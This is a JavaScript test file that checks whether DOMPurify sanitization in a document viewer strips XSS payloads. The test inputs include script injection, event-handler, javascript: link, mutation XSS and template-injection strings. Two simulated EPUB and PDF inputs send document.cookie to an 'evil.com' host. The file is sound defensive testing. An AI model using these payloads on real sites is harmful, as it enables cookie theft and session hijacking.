/**
 * XSS Protection Tests for Document Viewer
 *
 * Tests DOMPurify integration in ReaderView.vue to ensure
 * all user-generated content is properly sanitized.
 */

const DOMPurify = require('dompurify');
const { JSDOM } = require('jsdom');

// Setup JSDOM for DOMPurify in Node.js environment
const window = new JSDOM('').window;
const purify = DOMPurify(window);

describe('XSS Protection - DOMPurify Sanitization', () => {

  // DOMPurify configuration matching ReaderView.vue
  const config = {
    ALLOWED_TAGS: [
      'p', 'br', 'strong', 'em', 'u', 'i', 'b', 'a', 'ul', 'ol', 'li',
      'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'blockquote', 'pre', 'code',
      'div', 'span', 'table', 'thead', 'tbody', 'tr', 'th', 'td'
    ],
    ALLOWED_ATTR: ['href', 'title', 'class', 'id', 'target', 'rel'],
    ALLOW_DATA_ATTR: false,
    SAFE_FOR_TEMPLATES: true,
    ALLOWED_URI_REGEXP: /^(?:(?:(?:f|ht)tps?|mailto|tel|callto|sms|cid|xmpp):|[^a-z]|[a-z+.\-]+(?:[^a-z+.\-:]|$))/i
  };

  describe('Script Injection Prevention', () => {
    test('should remove inline script tags', () => {
      const malicious = '<p>Hello</p><script>alert("XSS")</script>';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('<script>');
      expect(sanitized).not.toContain('alert');
      expect(sanitized).toContain('<p>Hello</p>');
    });

    test('should remove inline event handlers', () => {
      const malicious = '<p onclick="alert(\'XSS\')">Click me</p>';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('onclick');
      expect(sanitized).not.toContain('alert');
      expect(sanitized).toContain('Click me');
    });

    test('should remove javascript: protocol in links', () => {
      const malicious = '<a href="javascript:alert(\'XSS\')">Click</a>';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('javascript:');
      // DOMPurify removes the href entirely for dangerous protocols
      expect(sanitized).toMatch(/<a[^>]*>Click<\/a>/);
    });

    test('should remove data: URIs that could contain scripts', () => {
      const malicious = '<a href="data:text/html,<script>alert(\'XSS\')</script>">Click</a>';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('data:');
      expect(sanitized).not.toContain('<script>');
    });
  });

  describe('HTML Injection Prevention', () => {
    test('should remove iframe tags', () => {
      const malicious = '<p>Content</p><iframe src="evil.com"></iframe>';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('<iframe');
      expect(sanitized).toContain('<p>Content</p>');
    });

    test('should remove object and embed tags', () => {
      const malicious = '<object data="evil.swf"></object><embed src="evil.swf">';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('<object');
      expect(sanitized).not.toContain('<embed');
    });

    test('should remove dangerous SVG elements', () => {
      const malicious = '<svg><script>alert("XSS")</script></svg>';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('<svg');
      expect(sanitized).not.toContain('<script>');
    });
  });

  describe('Attribute Injection Prevention', () => {
    test('should remove data attributes', () => {
      const malicious = '<p data-custom="value">Content</p>';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('data-custom');
      expect(sanitized).toContain('Content');
    });

    test('should only allow safe attributes', () => {
      const input = '<p style="color:red" onclick="alert()" class="safe">Text</p>';
      const sanitized = purify.sanitize(input, config);

      expect(sanitized).not.toContain('style');
      expect(sanitized).not.toContain('onclick');
      expect(sanitized).toContain('class="safe"');
      expect(sanitized).toContain('Text');
    });
  });

  describe('Safe Content Preservation', () => {
    test('should preserve safe HTML structure', () => {
      const safe = '<h1>Title</h1><p>Paragraph with <strong>bold</strong> and <em>italic</em>.</p>';
      const sanitized = purify.sanitize(safe, config);

      expect(sanitized).toBe(safe);
    });

    test('should preserve safe links', () => {
      const safe = '<a href="https://example.com" target="_blank" rel="noopener">Link</a>';
      const sanitized = purify.sanitize(safe, config);

      expect(sanitized).toContain('href="https://example.com"');
      expect(sanitized).toContain('target="_blank"');
      expect(sanitized).toContain('rel="noopener"');
    });

    test('should preserve lists and tables', () => {
      const safe = `
        <ul>
          <li>Item 1</li>
          <li>Item 2</li>
        </ul>
        <table>
          <thead><tr><th>Header</th></tr></thead>
          <tbody><tr><td>Data</td></tr></tbody>
        </table>
      `;
      const sanitized = purify.sanitize(safe, config);

      expect(sanitized).toContain('<ul>');
      expect(sanitized).toContain('<li>Item 1</li>');
      expect(sanitized).toContain('<table>');
      expect(sanitized).toContain('<thead>');
    });

    test('should preserve code blocks', () => {
      const safe = '<pre><code>const x = 1;\nconsole.log(x);</code></pre>';
      const sanitized = purify.sanitize(safe, config);

      expect(sanitized).toContain('<pre>');
      expect(sanitized).toContain('<code>');
      expect(sanitized).toContain('const x = 1;');
    });
  });

  describe('Edge Cases and Complex Attacks', () => {
    test('should handle nested script injection attempts', () => {
      const malicious = '<div><p><script>alert("nested")</script></p></div>';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('<script>');
      expect(sanitized).toContain('<div>');
      expect(sanitized).toContain('<p>');
    });

    test('should handle encoded script attempts', () => {
      const malicious = '<img src=x onerror="alert(\'XSS\')">';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('onerror');
      expect(sanitized).not.toContain('alert');
    });

    test('should handle template injection attempts', () => {
      const malicious = '<p>{{constructor.constructor("alert(1)")()}}</p>';
      const sanitized = purify.sanitize(malicious, config);

      // Should treat as plain text, not execute template
      expect(sanitized).toContain('{{constructor');
    });

    test('should handle mutation XSS attempts', () => {
      const malicious = '<noscript><p title="</noscript><img src=x onerror=alert(1)>">';
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('onerror');
      expect(sanitized).not.toContain('<img');
    });
  });

  describe('Content Processing Flow', () => {
    test('should sanitize plain text converted to HTML', () => {
      // Simulate processedContent computation
      const plainText = 'Hello <script>alert("XSS")</script> World';
      const htmlContent = `<p>${plainText}</p>`;
      const sanitized = purify.sanitize(htmlContent, config);

      expect(sanitized).not.toContain('<script>');
      expect(sanitized).toContain('Hello');
      expect(sanitized).toContain('World');
    });

    test('should sanitize pre-processed HTML content', () => {
      const processedHTML = '<div><p>Safe</p><script>alert("XSS")</script></div>';
      const sanitized = purify.sanitize(processedHTML, config);

      expect(sanitized).toContain('<div><p>Safe</p></div>');
      expect(sanitized).not.toContain('<script>');
    });
  });

  describe('Real-World Attack Vectors', () => {
    test('should prevent XSS through markdown injection', () => {
      const malicious = '[Click me](javascript:alert("XSS"))';
      // Simulate markdown to HTML conversion
      const html = `<a href="javascript:alert(&quot;XSS&quot;)">Click me</a>`;
      const sanitized = purify.sanitize(html, config);

      expect(sanitized).not.toContain('javascript:');
    });

    test('should prevent XSS through EPUB content', () => {
      const malicious = `
        <div class="chapter">
          <h1>Chapter Title</h1>
          <p>Content here</p>
          <script>
            // Malicious code from EPUB
            window.location = "https://evil.com/steal?data=" + document.cookie;
          </script>
        </div>
      `;
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('<script>');
      expect(sanitized).not.toContain('window.location');
      expect(sanitized).toContain('Chapter Title');
      expect(sanitized).toContain('Content here');
    });

    test('should prevent XSS through PDF converted HTML', () => {
      const malicious = `
        <div class="page">
          <p>Document content</p>
          <img src="x" onerror="fetch('https://evil.com/log?cookie=' + document.cookie)">
        </div>
      `;
      const sanitized = purify.sanitize(malicious, config);

      expect(sanitized).not.toContain('onerror');
      expect(sanitized).toContain('Document content');
    });
  });

  describe('Performance and Stability', () => {
    test('should handle large content efficiently', () => {
      const largeContent = '<p>' + 'Safe text. '.repeat(10000) + '</p>';
      const start = Date.now();
      const sanitized = purify.sanitize(largeContent, config);
      const duration = Date.now() - start;

      expect(sanitized).toContain('Safe text.');
      expect(duration).toBeLessThan(1000); // Should complete in under 1 second
    });

    test('should handle empty content gracefully', () => {
      expect(purify.sanitize('', config)).toBe('');
      expect(purify.sanitize(null, config)).toBe('');
      expect(purify.sanitize(undefined, config)).toBe('');
    });

    test('should handle malformed HTML', () => {
      const malformed = '<p>Unclosed paragraph<div>Nested without close';
      const sanitized = purify.sanitize(malformed, config);

      // Should fix structure automatically
      expect(sanitized).toContain('Unclosed paragraph');
      expect(sanitized).toContain('Nested without close');
    });
  });
});

describe('Security Headers and CSP Integration', () => {
  test('should document required Content Security Policy', () => {
    const requiredCSP = {
      'default-src': ["'self'"],
      'script-src': ["'self'"], // No unsafe-inline or unsafe-eval
      'style-src': ["'self'", "'unsafe-inline'"], // Tailwind requires inline styles
      'img-src': ["'self'", 'data:', 'https:'],
      'connect-src': ["'self'", 'http://localhost:*'], // API connections
      'font-src': ["'self'"],
      'object-src': ["'none'"],
      'base-uri': ["'self'"],
      'form-action': ["'self'"]
    };

    // This test documents the required CSP configuration
    expect(requiredCSP).toBeDefined();
    expect(requiredCSP['script-src']).not.toContain("'unsafe-inline'");
    expect(requiredCSP['script-src']).not.toContain("'unsafe-eval'");
  });
});
